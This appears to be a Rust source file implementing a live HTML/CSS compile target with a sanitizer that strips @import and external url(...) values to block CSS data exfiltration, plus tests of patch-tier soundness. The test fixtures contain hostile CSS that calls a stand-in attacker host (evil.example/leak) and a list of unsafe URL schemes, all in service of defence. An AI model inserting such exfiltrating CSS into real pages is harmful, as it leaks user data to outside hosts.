//! `LiveTarget` implementation for `target html` (CSS/React).
//!
//! Enforces the **byte-identity Tier 1 invariant**: `structural_fingerprint` is the exact
//! 128-bit hash of the generated `.pc.tsx` module bytes, so `PatchTier::StyleOnly` is
//! emitted if and only if the rendered React module is byte-identical to the prior revision.

use std::collections::BTreeMap;
use std::path::Path;

use paperclip::{validate_graph, PcGraph, TargetSchemaRegistry};
use paperclip::live::{content_hash_hex, LiveTarget, LiveTargetOutput};

use crate::css::{emit_react_tsx, lower_html_css};
use crate::schema::html_target_schema;

/// Sanitize live-injected CSS against outbound network exfiltration (e.g. external `url(...)`
/// paired with attribute selectors on logged-in screens, or `@import` directives).
///
/// Replaces any external `url(...)` (`http:`, `https:`, `//`, `ftp:`, `javascript:`) with `none`
/// and drops `@import ...;` statements while preserving local relative assets, `var(...)`,
/// `calc(...)`, gradients, and all normal CSS declarations.
pub fn sanitize_live_css(css: &str) -> String {
    // 1. Strip all `@import ...;` directives (whether at line start or mid-line), UTF-8 safely.
    let mut no_imports = String::with_capacity(css.len());
    let raw_bytes = css.as_bytes();
    let mut k = 0;
    while k < raw_bytes.len() {
        if raw_bytes
            .get(k..k + 7)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"@import"))
        {
            let prev_is_ident = k > 0 && (raw_bytes[k - 1].is_ascii_alphanumeric() || raw_bytes[k - 1] == b'-');
            let next_is_ident = raw_bytes
                .get(k + 7)
                .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'-');
            if !prev_is_ident && !next_is_ident {
                // Skip through the terminating `;` or newline.
                k += 7;
                while k < raw_bytes.len() && raw_bytes[k] != b';' && raw_bytes[k] != b'\n' {
                    k += 1;
                }
                if k < raw_bytes.len() {
                    k += 1;
                }
                continue;
            }
        }
        let ch = css[k..].chars().next().unwrap();
        no_imports.push(ch);
        k += ch.len_utf8();
    }

    // 2. Neutralize external `url(...)` calls case-insensitively (UTF-8 byte-boundary safe)
    let bytes = no_imports.as_bytes();
    let mut out = String::with_capacity(no_imports.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes
            .get(i..i + 4)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"url("))
        {
            if let Some(rel_end) = no_imports[i + 4..].find(')') {
                let inner = no_imports[i + 4..i + 4 + rel_end]
                    .trim()
                    .trim_matches(|c| c == '"' || c == '\'')
                    .trim();
                let lower = inner.to_ascii_lowercase();
                let is_unsafe = lower.starts_with("http://")
                    || lower.starts_with("https://")
                    || lower.starts_with("//")
                    || lower.starts_with("ftp:")
                    || lower.starts_with("javascript:")
                    || lower.starts_with("data:text/html")
                    || lower.starts_with("data:image/svg");
                if is_unsafe {
                    out.push_str("none");
                } else {
                    out.push_str(&no_imports[i..=i + 4 + rel_end]);
                }
                i += 4 + rel_end + 1;
                continue;
            }
        }
        let ch = no_imports[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// First-party `target html` implementation of [`LiveTarget`].
#[derive(Debug, Clone, Default)]
pub struct HtmlLiveTarget {
    /// When true (live WebSocket / dev overlay mode), strips external `url(...)` and `@import`
    /// from `style_payload` to prevent CSS data exfiltration.
    pub sanitize_css: bool,
}

impl HtmlLiveTarget {
    pub fn live_safe() -> Self {
        Self { sanitize_css: true }
    }
}

impl LiveTarget for HtmlLiveTarget {
    fn target_id(&self) -> &str {
        "html"
    }

    fn compile_entry(&self, graph: &PcGraph, entry: &str) -> Result<LiveTargetOutput, String> {
        let lowered = lower_html_css(graph)?;
        let file_name = Path::new(entry)
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("component.pc");
        let css_import = format!("./{file_name}.css");
        let tsx = emit_react_tsx(&lowered, &css_import);

        let style_payload = if self.sanitize_css {
            sanitize_live_css(&lowered.css)
        } else {
            lowered.css.clone()
        };

        let structural_fingerprint = content_hash_hex(tsx.as_bytes());
        let style_hash = content_hash_hex(style_payload.as_bytes());

        let mut registry = TargetSchemaRegistry::default();
        registry.register(html_target_schema());
        let diagnostics = validate_graph(graph, &registry);

        let mut artifacts = BTreeMap::new();
        artifacts.insert(".tsx".to_string(), tsx);
        artifacts.insert(".css".to_string(), lowered.css);

        Ok(LiveTargetOutput {
            structural_fingerprint,
            style_hash,
            style_payload,
            artifacts,
            diagnostics,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use paperclip::MemoryFileLoader;
    use paperclip::live::{LiveSession, PatchTier};

    #[test]
    fn sanitize_live_css_strips_external_urls_and_imports_while_preserving_valid_css() {
        let raw = r#"@import url("https://evil.example/a.css");
:root { --surface: #121216; }
.card {
  background: url("https://evil.example/leak?x=a"), linear-gradient(135deg, var(--surface), #000);
  mask-image: url(//evil.example/m.svg);
  list-style-image: url('data:image/svg+xml,<svg/>');
  cursor: url("./local.png"), pointer;
}"#;
        let clean = sanitize_live_css(raw);
        assert!(!clean.contains("@import"), "{clean}");
        assert!(!clean.contains("evil.example"), "{clean}");
        assert!(!clean.contains("data:image/svg"), "{clean}");
        assert!(clean.contains("background: none, linear-gradient(135deg, var(--surface), #000);"), "{clean}");
        assert!(clean.contains("cursor: url(\"./local.png\"), pointer;"), "{clean}");
    }

    #[test]
    fn differential_soundness_tier1_never_emits_when_tsx_bytes_differ() {
        let tokens_v1 = r#"
target any
public variant light
public token {
  surface: #121216
  ink: #f3f2ed
  space05: 16px
}
token variant light {
  surface: #ffffff
  ink: #111216
}
"#;
        let card_v1 = r#"
target html
import "./tokens.pc" as theme
public component Card {
  variant active
  render div root {
    style {
      background: theme.surface
      color: theme.ink
      padding: theme.space05
    }
    style variant active {
      borderColor: #6095ff
    }
    span title {
      text "Hello"
    }
  }
}
"#;

        let loader = MemoryFileLoader::default()
            .with_file("tokens.pc", tokens_v1)
            .with_file("card.pc", card_v1);

        let mut session = LiveSession::new(HtmlLiveTarget::live_safe());
        let init_tok = session.register_entry("tokens.pc", &loader);
        let init_card = session.register_entry("card.pc", &loader);
        let mut last_tsx = init_card.artifacts.get(".tsx").unwrap().clone();
        assert!(init_tok.ok && init_card.ok);

        // Sequence of diverse edits: (file, new_source, expected_tier_for_card)
        let edits: Vec<(&str, String, PatchTier)> = vec![
            // 1. Token color edit -> StyleOnly for card.pc!
            (
                "tokens.pc",
                tokens_v1.replace("#121216", "#181820"),
                PatchTier::StyleOnly,
            ),
            // 2. Token variant light edit -> StyleOnly!
            (
                "tokens.pc",
                tokens_v1.replace("#ffffff", "#f8f9fb"),
                PatchTier::StyleOnly,
            ),
            // 3. Adding a style declaration -> StyleOnly!
            (
                "card.pc",
                card_v1.replace("padding: theme.space05", "padding: theme.space05\n      radius: 12px"),
                PatchTier::StyleOnly,
            ),
            // 4. Deleting a style declaration -> StyleOnly (whole-sheet replaceSync handles deletion!)
            (
                "card.pc",
                card_v1.replace("padding: theme.space05", ""),
                PatchTier::StyleOnly,
            ),
            // 5. Changing default text -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("Hello", "Updated Title"),
                PatchTier::Structural,
            ),
            // 6. Inserting an element at top (shifts ordinal hashes!) -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("span title {", "div badge { text \"New\" }\n    span title {"),
                PatchTier::Structural,
            ),
            // 7. Adding a prop -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("  variant active\n", "  prop subtitle = \"Sub\"\n  variant active\n"),
                PatchTier::Structural,
            ),
        ];

        let mut mem_sources = MemoryFileLoader::default()
            .with_file("tokens.pc", tokens_v1)
            .with_file("card.pc", card_v1);

        for (idx, (file, new_src, expected_tier)) in edits.into_iter().enumerate() {
            mem_sources = mem_sources.with_file(file, new_src.clone());
            let envs = session.update_file(file, new_src, Some("test".to_string()), &loader);
            let card_env = envs
                .iter()
                .find(|e| e.file == "card.pc")
                .expect("card.pc must be affected");
            assert!(card_env.ok, "edit {idx} failed: {:?}", card_env.error);
            assert_eq!(
                card_env.tier, expected_tier,
                "edit {idx} tier mismatch: got {:?}, expected {:?}",
                card_env.tier, expected_tier
            );

            // Independently recompile .pc.tsx from scratch and verify byte-identity soundness!
            let fresh_graph = PcGraph::load("card.pc", &mem_sources).unwrap();
            let fresh_lowered = lower_html_css(&fresh_graph).unwrap();
            let fresh_tsx = emit_react_tsx(&fresh_lowered, "./card.pc.css");
            if card_env.tier == PatchTier::StyleOnly {
                assert_eq!(
                    fresh_tsx, last_tsx,
                    "SOUNDNESS VIOLATION on edit {idx}: StyleOnly emitted despite .pc.tsx change!"
                );
            } else if card_env.tier == PatchTier::Structural {
                last_tsx = fresh_tsx;
            }
        }
    }

    #[test]
    fn sanitize_live_css_handles_multibyte_utf8_and_midline_imports_without_panic() {
        let css = "/* 🚀🔥 */ .card { content: \"—é🎉\"; background: url(\"https://evil.example/track.png\"); } @import \"https://evil.example/x.css\"; .ok { background: url(\"./local.png\"); }";
        let clean = sanitize_live_css(css);
        assert!(!clean.contains("https://evil.example"));
        assert!(!clean.contains("@import"));
        assert!(clean.contains("—é🎉"));
        assert!(clean.contains("url(\"./local.png\")"));
    }
}
